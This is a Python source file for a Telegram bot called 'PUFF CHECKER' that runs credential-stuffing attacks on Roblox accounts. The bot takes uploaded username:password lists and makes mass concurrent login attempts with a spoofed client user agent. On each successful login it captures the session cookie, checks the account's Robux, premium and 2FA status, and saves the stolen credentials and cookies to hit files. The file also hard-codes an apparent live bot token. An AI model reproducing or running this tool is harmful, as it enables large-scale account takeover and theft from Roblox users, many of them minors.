"""
██████╗ ██╗   ██╗███████╗███████╗     ██████╗██╗  ██╗███████╗ ██████╗██╗  ██╗███████╗██████╗
██╔══██╗██║   ██║██╔════╝██╔════╝    ██╔════╝██║  ██║██╔════╝██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██████╔╝██║   ██║█████╗  █████╗      ██║     ███████║█████╗  ██║     █████╔╝ █████╗  ██████╔╝
██╔═══╝ ██║   ██║██╔══╝  ██╔══╝      ██║     ██╔══██║██╔══╝  ██║     ██╔═██╗ ██╔══╝  ██╔══██╗
██║     ╚██████╔╝██║     ██║         ╚██████╗██║  ██║███████╗╚██████╗██║  ██╗███████╗██║  ██║
╚═╝      ╚═════╝ ╚═╝     ╚═╝          ╚═════╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝

PUFF CHECKER — Roblox Account Checker Telegram Bot
Runtime: Python 3.10+
Deps: python-telegram-bot==20.7, aiohttp, colorama
Run: python bot.py
"""

# ══════════════════════════════════════════════════════════════════════════════
# §24  CONFIG
# ══════════════════════════════════════════════════════════════════════════════
BOT_TOKEN     = "8925288954:AAGJ6Ui4Sv-PtyT8K8jS8JHKiyJr8s5iZJY "
KEY_HASH      = "8c6976e5b5410415bde908bd4dee15dfb167a9c873fc4bb8a81f6f2ab448a918"  # sha256("admin")
EXPIRY_EPOCH  = 0           # 0 = never; unix timestamp = hard cutoff
ADMINS        = [8201069169] # your telegram user_id(s)
THREADS       = 100         # concurrent checker coroutines
DELAY_MS      = 0           # ms between requests per worker (0 = no throttle)
TIMEOUT_S     = 10          # per-request timeout seconds
MAX_COMBO     = 100_000     # max lines accepted per upload
DEDUP         = True        # deduplicate combos on load
OUTPUT_DIR    = "output"
WEBHOOK_URL   = ""          # empty = polling; set to https://... for webhook
MAX_KEY_TRIES = 3           # failed key attempts before auto-ban

# ══════════════════════════════════════════════════════════════════════════════
# IMPORTS
# ══════════════════════════════════════════════════════════════════════════════
import asyncio
import hashlib
import json
import logging
import os
import sys
import time
from collections import deque
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional, Any

import aiohttp
from colorama import Fore, Style, init as colorama_init
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    InputFile, BotCommand,
)
from telegram.constants import ParseMode
from telegram.error import TelegramError, Flood
from telegram.ext import (
    Application, ApplicationBuilder, CommandHandler, MessageHandler,
    CallbackQueryHandler, ConversationHandler, ContextTypes,
    filters,
)

colorama_init(autoreset=True)
logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("PUFF")

# ══════════════════════════════════════════════════════════════════════════════
# PATHS
# ══════════════════════════════════════════════════════════════════════════════
AUTH_FILE        = Path("auth.json")
BANNED_FILE      = Path("banned.json")
TEMP_BANS_FILE   = Path("temp_bans.json")
ATTEMPTS_FILE    = Path("attempts.json")
ANNOUNCE_FILE    = Path("announcements.json")
CONFIG_FILE      = Path("config.json")
LOGS_DIR         = Path("logs")
OUTPUT_PATH      = Path(OUTPUT_DIR)

for _d in (LOGS_DIR, OUTPUT_PATH):
    _d.mkdir(parents=True, exist_ok=True)

# ══════════════════════════════════════════════════════════════════════════════
# ROBLOX API ENDPOINTS
# ══════════════════════════════════════════════════════════════════════════════
ROBLOX_LOGIN_URL    = "https://auth.roblox.com/v2/login"
ROBLOX_CSRF_URL     = "https://auth.roblox.com/v1/logout"
ROBLOX_USER_URL     = "https://users.roblox.com/v1/users/{uid}"
ROBLOX_CURRENCY_URL = "https://economy.roblox.com/v1/users/{uid}/currency"
ROBLOX_PREMIUM_URL  = "https://premiumfeatures.roblox.com/v1/users/{uid}/validate-membership"
ROBLOX_2FA_URL      = "https://auth.roblox.com/v2/twostepverification/metadata"

# ══════════════════════════════════════════════════════════════════════════════
# CONVERSATION STATES
# ══════════════════════════════════════════════════════════════════════════════
(
    ST_AWAIT_KEY,
    ST_AWAIT_COMBO,
    ST_ADMIN_BAN_ID,
    ST_ADMIN_BAN_REASON,
    ST_ADMIN_TEMPBAN_ID,
    ST_ADMIN_TEMPBAN_DUR,
    ST_ADMIN_TEMPBAN_REASON,
    ST_ADMIN_UNBAN_ID,
    ST_ADMIN_DEAUTH_ID,
    ST_ADMIN_USERINFO_ID,
    ST_ADMIN_ANNOUNCE,
    ST_ADMIN_ANNOUNCE_CONFIRM,
    ST_ADMIN_REGEN_KEY,
    ST_ADMIN_SHUTDOWN_CONFIRM,
    ST_ADMIN_RESTART_CONFIRM,
    ST_ADMIN_EXPORT_DATE,
    ST_SINGLE_CHECK_USER,
    ST_SINGLE_CHECK_PASS,
) = range(18)

# ══════════════════════════════════════════════════════════════════════════════
# GLOBAL STATE  (all mutations go through asyncio.Lock)
# ══════════════════════════════════════════════════════════════════════════════
_state_lock         = asyncio.Lock()
authorized_users:   set[int]        = set()
banned_users:       dict[int, dict] = {}   # {uid: {reason, banned_by, ts}}
temp_bans:          dict[int, dict] = {}   # {uid: {expires_at, reason, banned_by}}
key_attempts:       dict[int, int]  = {}   # {uid: count}
active_sessions:    dict[int, dict] = {}   # {uid: session_dict}
global_stats: dict = {
    "total_checks": 0, "total_hits": 0, "total_dead": 0,
    "cpm_peak": 0, "today_checks": 0, "today_hits": 0,
    "today_date": datetime.now(timezone.utc).date().isoformat(),
}
announcement_history: list[dict] = []
user_seen_announcements: dict[int, int] = {}  # {uid: last_seen_index}
runtime_key_hash: str = KEY_HASH           # overridden by config.json regen

# CSRF token shared across all workers — one refresh at a time
_csrf_token: Optional[str] = None
_csrf_lock  = asyncio.Lock()

# ══════════════════════════════════════════════════════════════════════════════
# PERSISTENCE — atomic write helpers
# ══════════════════════════════════════════════════════════════════════════════
def _atomic_write(path: Path, data: Any) -> None:
    tmp = path.with_suffix(".tmp")
    tmp.write_text(json.dumps(data, indent=2, default=str), encoding="utf-8")
    os.replace(tmp, path)

def _load_json(path: Path, default: Any) -> Any:
    try:
        return json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, json.JSONDecodeError):
        return default

def save_auth()      -> None: _atomic_write(AUTH_FILE,      list(authorized_users))
def save_banned()    -> None: _atomic_write(BANNED_FILE,    banned_users)
def save_temp_bans() -> None: _atomic_write(TEMP_BANS_FILE, temp_bans)
def save_attempts()  -> None: _atomic_write(ATTEMPTS_FILE,  key_attempts)
def save_announces() -> None: _atomic_write(ANNOUNCE_FILE,  announcement_history)

def save_all() -> None:
    save_auth(); save_banned(); save_temp_bans()
    save_attempts(); save_announces()

def load_all() -> None:
    global authorized_users, banned_users, temp_bans, key_attempts
    global announcement_history, runtime_key_hash
    authorized_users    = set(_load_json(AUTH_FILE,      []))
    banned_users        = {int(k): v for k, v in _load_json(BANNED_FILE,    {}).items()}
    temp_bans           = {int(k): v for k, v in _load_json(TEMP_BANS_FILE, {}).items()}
    key_attempts        = {int(k): v for k, v in _load_json(ATTEMPTS_FILE,  {}).items()}
    announcement_history = _load_json(ANNOUNCE_FILE, [])
    cfg = _load_json(CONFIG_FILE, {})
    if "KEY_HASH" in cfg:
        runtime_key_hash = cfg["KEY_HASH"]

# ══════════════════════════════════════════════════════════════════════════════
# BAN / AUTH HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def _now_ts() -> int:
    return int(time.time())

def is_expired() -> bool:
    return EXPIRY_EPOCH != 0 and _now_ts() > EXPIRY_EPOCH

def is_perm_banned(uid: int) -> bool:
    return uid in banned_users

def is_temp_banned(uid: int) -> Optional[int]:
    """Returns expires_at if currently temp-banned, else None."""
    entry = temp_bans.get(uid)
    if not entry:
        return None
    if _now_ts() < entry["expires_at"]:
        return entry["expires_at"]
    # expired — auto-lift
    temp_bans.pop(uid, None)
    save_temp_bans()
    return None

def is_admin(uid: int) -> bool:
    return uid in ADMINS

def sha256(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()

def parse_duration(raw: str) -> Optional[int]:
    """Parse '1h', '30m', '7d', '90s' → seconds. None on parse fail."""
    units = {"s": 1, "m": 60, "h": 3600, "d": 86400}
    raw = raw.strip().lower()
    if raw and raw[-1] in units:
        try:
            return int(raw[:-1]) * units[raw[-1]]
        except ValueError:
            return None
    return None

# ══════════════════════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════════════════════
def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📂 Upload Combo",   callback_data="upload_combo"),
         InlineKeyboardButton("📊 My Stats",       callback_data="my_stats")],
        [InlineKeyboardButton("▶️ Start Check",    callback_data="start_check"),
         InlineKeyboardButton("⏹ Stop Check",      callback_data="stop_check")],
        [InlineKeyboardButton("🎯 Single Check",   callback_data="single_check"),
         InlineKeyboardButton("📥 Get Hits",       callback_data="get_hits")],
        [InlineKeyboardButton("🗑 Clear Session",  callback_data="clear_session"),
         InlineKeyboardButton("📣 Announcements",  callback_data="announcements")],
        [InlineKeyboardButton("ℹ️ Help",           callback_data="help")],
    ])

def admin_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👥 Active Users",   callback_data="adm_active"),
         InlineKeyboardButton("📊 Global Stats",   callback_data="adm_gstats")],
        [InlineKeyboardButton("📣 Announce",       callback_data="adm_announce"),
         InlineKeyboardButton("🔑 Regen Key",      callback_data="adm_regenkey")],
        [InlineKeyboardButton("🚫 Ban User",       callback_data="adm_ban"),
         InlineKeyboardButton("⏱ Temp Ban",        callback_data="adm_tempban")],
        [InlineKeyboardButton("✅ Unban User",     callback_data="adm_unban"),
         InlineKeyboardButton("🔓 Deauth User",    callback_data="adm_deauth")],
        [InlineKeyboardButton("📋 User List",      callback_data="adm_userlist_0"),
         InlineKeyboardButton("🕵️ User Info",      callback_data="adm_userinfo")],
        [InlineKeyboardButton("📜 Check Logs",     callback_data="adm_logs_0"),
         InlineKeyboardButton("💾 Export Hits",    callback_data="adm_exporthits")],
        [InlineKeyboardButton("🛑 Shutdown",       callback_data="adm_shutdown"),
         InlineKeyboardButton("🔄 Restart",        callback_data="adm_restart")],
    ])

def back_kb(cb: str = "back_main") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data=cb)]])

def confirm_kb(yes_cb: str, no_cb: str = "back_main") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("✅ Confirm", callback_data=yes_cb),
        InlineKeyboardButton("❌ Cancel",  callback_data=no_cb),
    ]])

# ══════════════════════════════════════════════════════════════════════════════
# GATE MIDDLEWARE — called at top of every handler
# ══════════════════════════════════════════════════════════════════════════════
async def gate(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> bool:
    """
    Returns True if the user may proceed.
    Handles: perm ban, temp ban, expiry, auth check.
    Does NOT send key-gate reply — that's /start's job.
    """
    uid = update.effective_user.id

    if is_perm_banned(uid):
        if update.callback_query:
            await update.callback_query.answer("🚫 You are banned.", show_alert=True)
        elif update.message:
            await update.message.reply_text("🚫 You have been banned from PUFF CHECKER.")
        return False

    exp = is_temp_banned(uid)
    if exp:
        dt = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
        msg = f"⏱ You are temporarily banned. Expires: {dt}"
        if update.callback_query:
            await update.callback_query.answer(msg, show_alert=True)
        elif update.message:
            await update.message.reply_text(msg)
        return False

    if is_expired():
        msg = "🔑 This checker has expired. Contact the admin."
        if update.callback_query:
            await update.callback_query.answer(msg, show_alert=True)
        elif update.message:
            await update.message.reply_text(msg)
        return False

    return True

# ══════════════════════════════════════════════════════════════════════════════
# §1  KEY SYSTEM — /start + key entry
# ══════════════════════════════════════════════════════════════════════════════
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid  = update.effective_user.id
    name = update.effective_user.username or update.effective_user.first_name

    if not await gate(update, ctx):
        return ConversationHandler.END

    if uid in authorized_users:
        # §11 unread badge
        unseen = _unseen_announce_count(uid)
        badge  = f" (📣 {unseen} new)" if unseen else ""
        await update.message.reply_text(
            f"✅ Welcome back, @{name}!\n\n🔫 *PUFF CHECKER* — armed and ready.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(),
        )
        return ConversationHandler.END

    await update.message.reply_text(
        "🔫 *PUFF CHECKER*\n\n🔑 ENTER KEY:",
        parse_mode=ParseMode.MARKDOWN,
    )
    return ST_AWAIT_KEY

async def handle_key_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    uid      = update.effective_user.id
    username = update.effective_user.username or str(uid)
    raw_key  = update.message.text.strip()

    if not await gate(update, ctx):
        return ConversationHandler.END

    attempts = key_attempts.get(uid, 0) + 1
    key_attempts[uid] = attempts
    # Log attempt
    log_entry = {
        "user_id": uid, "username": username,
        "attempt": attempts, "timestamp": _now_ts(),
    }
    existing = _load_json(ATTEMPTS_FILE, [])
    existing.append(log_entry)
    _atomic_write(ATTEMPTS_FILE, existing)

    if sha256(raw_key) == runtime_key_hash:
        async with _state_lock:
            authorized_users.add(uid)
            key_attempts.pop(uid, None)
        save_auth()
        await update.message.reply_text(
            "✅ *KEY ACCEPTED — CHECKER ARMED*",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=main_menu_kb(),
        )
        return ConversationHandler.END

    # Wrong key
    remaining = MAX_KEY_TRIES - attempts
    if attempts >= MAX_KEY_TRIES:
        async with _state_lock:
            banned_users[uid] = {
                "reason": "Max key attempts exceeded",
                "banned_by": "system",
                "timestamp": _now_ts(),
            }
        save_banned()
        await update.message.reply_text("🚫 Too many wrong attempts. You have been banned.")
        return ConversationHandler.END

    await update.message.reply_text(
        f"❌ Wrong key. {remaining} attempt(s) remaining."
    )
    return ST_AWAIT_KEY

# ══════════════════════════════════════════════════════════════════════════════
# §17  COMBO UPLOAD
# ══════════════════════════════════════════════════════════════════════════════
def _init_session(uid: int) -> dict:
    """Create a fresh session dict for a user."""
    return {
        "combo":     deque(),
        "total":     0,
        "hits":      [],
        "dead":      0,
        "locked":    0,
        "errors":    0,
        "checked":   0,
        "cpm":       0,
        "running":   False,
        "start_ts":  0,
        "stop_flag": False,
        "msg_id":    None,     # live UI message id
        "chat_id":   None,
        "session_id": datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S"),
        "last_seen_announce": len(announcement_history),
    }

def _get_session(uid: int) -> dict:
    if uid not in active_sessions:
        active_sessions[uid] = _init_session(uid)
    return active_sessions[uid]

def _parse_combos(raw: str) -> tuple[deque, int, int]:
    """
    Parse username:password lines.
    Returns (deque_of_tuples, valid_count, skipped_count).
    """
    seen:    set[str] = set()
    combos:  deque    = deque()
    skipped: int      = 0

    for line in raw.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            skipped += 1
            continue
        if ":" not in line:
            skipped += 1
            continue
        user, _, pwd = line.partition(":")
        if not user or not pwd:
            skipped += 1
            continue
        key = f"{user}:{pwd}"
        if DEDUP and key in seen:
            skipped += 1
            continue
        seen.add(key)
        combos.append((user, pwd))
        if len(combos) >= MAX_COMBO:
            break

    return combos, len(combos), skipped

async def cb_upload_combo(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q = update.callback_query
    await q.answer()
    if not await gate(update, ctx): return
    if q.from_user.id not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return
    ctx.user_data["awaiting_combo"] = True
    await q.edit_message_text(
        "📂 *UPLOAD COMBO*\n\nSend a `.txt` file or paste combos directly.\n"
        "Format: `username:password` — one per line.\n\n"
        f"Max: {MAX_COMBO:,} lines.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=back_kb(),
    )

async def handle_combo_message(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    if not await gate(update, ctx): return
    if uid not in authorized_users: return
    if not ctx.user_data.get("awaiting_combo"): return

    raw = ""
    if update.message.document:
        file = await update.message.document.get_file()
        raw  = (await file.download_as_bytearray()).decode("utf-8", errors="ignore")
    elif update.message.text:
        raw = update.message.text

    if not raw:
        await update.message.reply_text("❌ Empty input."); return

    combos, valid, skipped = _parse_combos(raw)
    sess = _get_session(uid)
    sess["combo"]    = combos
    sess["total"]    = valid
    sess["hits"]     = []
    sess["dead"]     = 0
    sess["locked"]   = 0
    sess["errors"]   = 0
    sess["checked"]  = 0

    ctx.user_data["awaiting_combo"] = False
    await update.message.reply_text(
        f"✅ *Combo loaded!*\n\n"
        f"✔️ Valid: `{valid:,}`\n"
        f"⏭ Skipped: `{skipped:,}`\n\n"
        f"Tap ▶️ *Start Check* to begin.",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=main_menu_kb(),
    )

# ══════════════════════════════════════════════════════════════════════════════
# §18  LOGIN FLOW + §19  ENRICHMENT
# ══════════════════════════════════════════════════════════════════════════════
async def _refresh_csrf(session: aiohttp.ClientSession) -> Optional[str]:
    """
    POST to /logout → 403 with x-csrf-token in headers.
    One refresh at a time via _csrf_lock.
    """
    global _csrf_token
    async with _csrf_lock:
        try:
            async with session.post(
                ROBLOX_CSRF_URL,
                timeout=aiohttp.ClientTimeout(total=TIMEOUT_S),
            ) as r:
                token = r.headers.get("x-csrf-token")
                if token:
                    _csrf_token = token
                    return token
        except Exception as e:
            log.warning(f"CSRF refresh failed: {e}")
        return None

async def _get_csrf(session: aiohttp.ClientSession) -> Optional[str]:
    global _csrf_token
    if _csrf_token:
        return _csrf_token
    return await _refresh_csrf(session)

async def _enrich_account(
    http: aiohttp.ClientSession,
    uid:    int,
    cookie: str,
) -> dict:
    """
    Fire 4 enrichment requests in parallel.
    Returns enrichment dict — partial results on individual failures.
    """
    headers = {"Cookie": f".ROBLOSECURITY={cookie}"}
    timeout = aiohttp.ClientTimeout(total=TIMEOUT_S)

    async def _get(url: str) -> Optional[dict]:
        try:
            async with http.get(url, headers=headers, timeout=timeout) as r:
                if r.status == 200:
                    return await r.json()
        except Exception:
            pass
        return None

    user_data, currency_data, premium_data, twofa_data = await asyncio.gather(
        _get(ROBLOX_USER_URL.format(uid=uid)),
        _get(ROBLOX_CURRENCY_URL.format(uid=uid)),
        _get(ROBLOX_PREMIUM_URL.format(uid=uid)),
        _get(ROBLOX_2FA_URL),
    )

    return {
        "id":          uid,
        "username":    (user_data or {}).get("name",          "unknown"),
        "displayName": (user_data or {}).get("displayName",   "unknown"),
        "created":     (user_data or {}).get("created",       "unknown"),
        "banned":      (user_data or {}).get("isBanned",      False),
        "robux":       (currency_data or {}).get("robux",     0),
        "premium":     premium_data is not None and premium_data is not False,
        "2fa":         (twofa_data or {}).get("enabled",      False),
    }

async def _check_one(
    http:     aiohttp.ClientSession,
    username: str,
    password: str,
) -> dict:
    """
    Full login attempt for one combo.
    Returns result dict with 'status' key:
      HIT | DEAD | 2FA | PIN_LOCKED | ERROR
    """
    csrf = await _get_csrf(http)
    if not csrf:
        return {"status": "ERROR", "reason": "CSRF unavailable"}

    payload = {
        "ctype":        "Username",
        "cvalue":       username,
        "password":     password,
        "captchaToken": "",
        "captchaId":    "",
    }
    headers = {
        "Content-Type": "application/json",
        "X-CSRF-Token": csrf,
        "User-Agent":   (
            "Roblox/WinInet 2.600.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko)"
        ),
        "Referer":      "https://www.roblox.com/",
        "Origin":       "https://www.roblox.com",
    }
    timeout = aiohttp.ClientTimeout(total=TIMEOUT_S)

    try:
        async with http.post(
            ROBLOX_LOGIN_URL,
            json=payload,
            headers=headers,
            timeout=timeout,
        ) as r:

            # §18 — CSRF stale: refresh and retry once
            if r.status == 403:
                new_csrf = r.headers.get("x-csrf-token")
                if new_csrf:
                    global _csrf_token
                    _csrf_token = new_csrf
                # Retry with fresh token
                headers["X-CSRF-Token"] = _csrf_token or csrf
                async with http.post(
                    ROBLOX_LOGIN_URL,
                    json=payload,
                    headers=headers,
                    timeout=timeout,
                ) as r2:
                    r = r2  # shadow outer r with retry result — intentional

            if r.status == 429:
                return {"status": "ERROR", "reason": "429_rate_limit"}

            if r.status in (400, 404):
                return {"status": "DEAD"}

            if r.status != 200:
                return {"status": "ERROR", "reason": f"HTTP {r.status}"}

            body = await r.json()

            # §18 — 2FA check
            if body.get("twoStepVerificationData"):
                return {"status": "2FA", "user": username, "pass": password}

            # Extract .ROBLOSECURITY cookie
            cookie_val = None
            for ck in r.cookies.values():
                if ck.key == ".ROBLOSECURITY":
                    cookie_val = ck.value
                    break
            if not cookie_val:
                # Sometimes buried in Set-Cookie header
                set_cookie = r.headers.get("Set-Cookie", "")
                if ".ROBLOSECURITY=" in set_cookie:
                    start = set_cookie.index(".ROBLOSECURITY=") + len(".ROBLOSECURITY=")
                    end   = set_cookie.index(";", start) if ";" in set_cookie[start:] else len(set_cookie)
                    cookie_val = set_cookie[start:end]

            if not cookie_val:
                return {"status": "DEAD"}

            uid = body.get("user", {}).get("id")
            if not uid:
                return {"status": "DEAD"}

            # §19 — enrich in parallel
            enrichment = await _enrich_account(http, uid, cookie_val)

            # §18 — PIN locked check
            pin_locked = body.get("accountPinRequired", False)

            return {
                "status":  "HIT",
                "user":    username,
                "pass":    password,
                "cookie":  cookie_val,
                "pin":     pin_locked,
                **enrichment,
            }

    except asyncio.TimeoutError:
        return {"status": "ERROR", "reason": "timeout"}
    except aiohttp.ClientError as e:
        return {"status": "ERROR", "reason": str(e)}
    except Exception as e:
        return {"status": "ERROR", "reason": str(e)}

# ══════════════════════════════════════════════════════════════════════════════
# OUTPUT FILE HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def _session_output_dir(uid: int, session_id: str) -> Path:
    p = OUTPUT_PATH / str(uid) / session_id
    p.mkdir(parents=True, exist_ok=True)
    return p

def _write_hit(uid: int, session_id: str, hit: dict) -> None:
    out = _session_output_dir(uid, session_id)
    line = (
        f"{hit.get('user')}|{hit.get('pass')}|{hit.get('cookie','')}|"
        f"{hit.get('id','')}|{hit.get('robux',0)}|{hit.get('premium',False)}|"
        f"{hit.get('2fa',False)}|{hit.get('pin',False)}\n"
    )
    with open(out / "hits.txt", "a", encoding="utf-8") as f:
        f.write(line)

def _write_dead(uid: int, session_id: str, user: str, pwd: str) -> None:
    out = _session_output_dir(uid, session_id)
    with open(out / "dead.txt", "a", encoding="utf-8") as f:
        f.write(f"{user}:{pwd}\n")

def _write_locked(uid: int, session_id: str, user: str, pwd: str, ltype: str) -> None:
    out = _session_output_dir(uid, session_id)
    with open(out / "locked.txt", "a", encoding="utf-8") as f:
        f.write(f"{user}|{pwd}|{ltype}\n")

def _write_error(uid: int, session_id: str, user: str, pwd: str, reason: str) -> None:
    out = _session_output_dir(uid, session_id)
    with open(out / "errors.txt", "a", encoding="utf-8") as f:
        f.write(f"{user}:{pwd}|{reason}\n")

def _write_session_log(uid: int, sess: dict) -> None:
    log_dir = LOGS_DIR / str(uid)
    log_dir.mkdir(parents=True, exist_ok=True)
    sid = sess.get("session_id", "unknown")
    elapsed = int(time.time()) - sess.get("start_ts", int(time.time()))
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01))
    summary = {
        "session_id":  sid,
        "user_id":     uid,
        "started":     datetime.fromtimestamp(sess.get("start_ts", 0), tz=timezone.utc).isoformat(),
        "ended":       datetime.now(timezone.utc).isoformat(),
        "combo_size":  sess["total"],
        "hits":        len(sess["hits"]),
        "dead":        sess["dead"],
        "locked":      sess["locked"],
        "errors":      sess["errors"],
        "cpm_avg":     cpm_avg,
    }
    _atomic_write(log_dir / f"{sid}.json", summary)

# ══════════════════════════════════════════════════════════════════════════════
# §20  LIVE CHECK UI BUILDER
# ══════════════════════════════════════════════════════════════════════════════
def _live_ui(sess: dict) -> str:
    elapsed  = int(time.time()) - sess.get("start_ts", int(time.time()))
    checked  = sess["checked"]
    total    = sess["total"]
    remaining = total - checked
    cpm      = sess.get("cpm", 0)
    eta_secs = int(remaining / (cpm / 60)) if cpm > 0 else 0
    eta_str  = f"{eta_secs // 60:02d}:{eta_secs % 60:02d}" if cpm else "--:--"
    elapsed_str = f"{elapsed // 60}m{elapsed % 60:02d}s"

    return (
        "🔫 *PUFF CHECKER — RUNNING*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:    `{len(sess['hits'])}`\n"
        f"❌ Dead:    `{sess['dead']}`\n"
        f"🔒 Locked: `{sess['locked']}`\n"
        f"⚠️ Errors:  `{sess['errors']}`\n"
        f"⚡ CPM:    `{cpm}`\n"
        f"📋 Queue:  `{remaining}/{total}`\n"
        f"⏱ ETA:    `{eta_str}`\n"
        f"🕐 Time:   `{elapsed_str}`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )

def _done_ui(sess: dict) -> str:
    elapsed = int(time.time()) - sess.get("start_ts", int(time.time()))
    cpm_avg = int(sess["checked"] / max(elapsed / 60, 0.01))
    return (
        "🔫 *PUFF CHECKER — COMPLETE*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Hits:    `{len(sess['hits'])}`\n"
        f"❌ Dead:    `{sess['dead']}`\n"
        f"🔒 Locked: `{sess['locked']}`\n"
        f"⚠️ Errors:  `{sess['errors']}`\n"
        f"📋 Total:  `{sess['total']}`\n"
        f"⚡ CPM avg: `{cpm_avg}`\n"
        f"⏱ Time:    `{elapsed // 60}m{elapsed % 60:02d}s`\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )

def _done_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📥 Download Hits", callback_data="get_hits"),
         InlineKeyboardButton("📊 Full Stats",    callback_data="my_stats")],
        [InlineKeyboardButton("🔄 Check Again",   callback_data="start_check"),
         InlineKeyboardButton("🏠 Menu",          callback_data="back_main")],
    ])

# ══════════════════════════════════════════════════════════════════════════════
# §18  CHECKER ENGINE
# ══════════════════════════════════════════════════════════════════════════════
async def _checker_engine(
    app:        Application,
    uid:        int,
    chat_id:    int,
    msg_id:     int,
    sess:       dict,
) -> None:
    """
    Main checker coroutine. Spins THREADS workers via semaphore.
    Updates live UI every 3 seconds.
    """
    sem       = asyncio.Semaphore(THREADS)
    combo_lock = asyncio.Lock()
    write_lock = asyncio.Lock()
    session_id = sess["session_id"]

    connector = aiohttp.TCPConnector(
        limit=THREADS + 20,
        ssl=False,                 # skip SSL verification for speed
        enable_cleanup_closed=True,
    )
    http = aiohttp.ClientSession(connector=connector)

    # Warm up CSRF
    await _get_csrf(http)

    cpm_window: list[float] = []
    last_ui_update = 0.0

    async def _worker():
        async with sem:
            async with combo_lock:
                if not sess["combo"] or sess["stop_flag"]:
                    return
                username, password = sess["combo"].popleft()

            if DELAY_MS:
                await asyncio.sleep(DELAY_MS / 1000)

            t0     = time.time()
            result = await _check_one(http, username, password)
            elapsed_ms = (time.time() - t0) * 1000

            async with write_lock:
                sess["checked"] += 1
                cpm_window.append(time.time())
                # keep only the last 60 seconds for CPM calc
                cutoff = time.time() - 60
                while cpm_window and cpm_window[0] < cutoff:
                    cpm_window.pop(0)
                sess["cpm"] = len(cpm_window)

                status = result.get("status")
                if status == "HIT":
                    sess["hits"].append(result)
                    async with _state_lock:
                        global_stats["total_hits"]  += 1
                        global_stats["today_hits"]  += 1
                    _write_hit(uid, session_id, result)
                    log.info(
                        Fore.GREEN +
                        f"[HIT] {username}:{password} | "
                        f"Robux:{result.get('robux',0)} | "
                        f"Premium:{result.get('premium')} | "
                        f"{elapsed_ms:.0f}ms"
                    )
                elif status in ("2FA", "PIN_LOCKED"):
                    sess["locked"] += 1
                    _write_locked(uid, session_id, username, password, status)
                elif status == "DEAD":
                    sess["dead"] += 1
                    _write_dead(uid, session_id, username, password)
                else:
                    sess["errors"] += 1
                    _write_error(uid, session_id, username, password, result.get("reason", ""))

                async with _state_lock:
                    global_stats["total_checks"] += 1
                    global_stats["today_checks"] += 1
                    global_stats["cpm_peak"] = max(global_stats["cpm_peak"], sess["cpm"])

    async def _ui_updater():
        nonlocal last_ui_update
        while sess["running"] and not sess["stop_flag"]:
            await asyncio.sleep(3)
            try:
                await app.bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=msg_id,
                    text=_live_ui(sess),
                    parse_mode=ParseMode.MARKDOWN,
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("⏹ Stop Check", callback_data="stop_check")]
                    ]),
                )
            except TelegramError:
                pass  # message unchanged → Telegram 400, harmless

    ui_task = asyncio.create_task(_ui_updater())

    try:
        while sess["combo"] and not sess["stop_flag"]:
            workers = [
                asyncio.create_task(_worker())
                for _ in range(min(THREADS, len(sess["combo"])))
            ]
            await asyncio.gather(*workers)
    finally:
        sess["running"] = False
        ui_task.cancel()
        await http.close()
        await connector.close()

    # Write session log
    _write_session_log(uid, sess)

    # Final UI edit
    try:
        await app.bot.edit_message_text(
            chat_id=chat_id,
            message_id=msg_id,
            text=_done_ui(sess),
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=_done_kb(),
        )
    except TelegramError:
        pass

# ══════════════════════════════════════════════════════════════════════════════
# START / STOP CHECK CALLBACKS
# ══════════════════════════════════════════════════════════════════════════════
async def cb_start_check(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    q   = update.callback_query
    uid = q.from_user.id
    await q.answer()
    if not await gate(update, ctx): return
    if uid not in authorized_users:
        await q.answer("🔑 Not authorized.", show_alert=True); return

    sess = _get_session(uid)
    if sess["running"]:
        await q.answer("⚠️ Check already running.", show_alert=True); return
    if not sess["combo"]:
        await q.answer("📂 No combo loaded. Upload first.", show_alert=True); return

    sess["running"]    = True
    sess["stop_flag"]  = False
    sess["start_ts"]   = int(time.time())
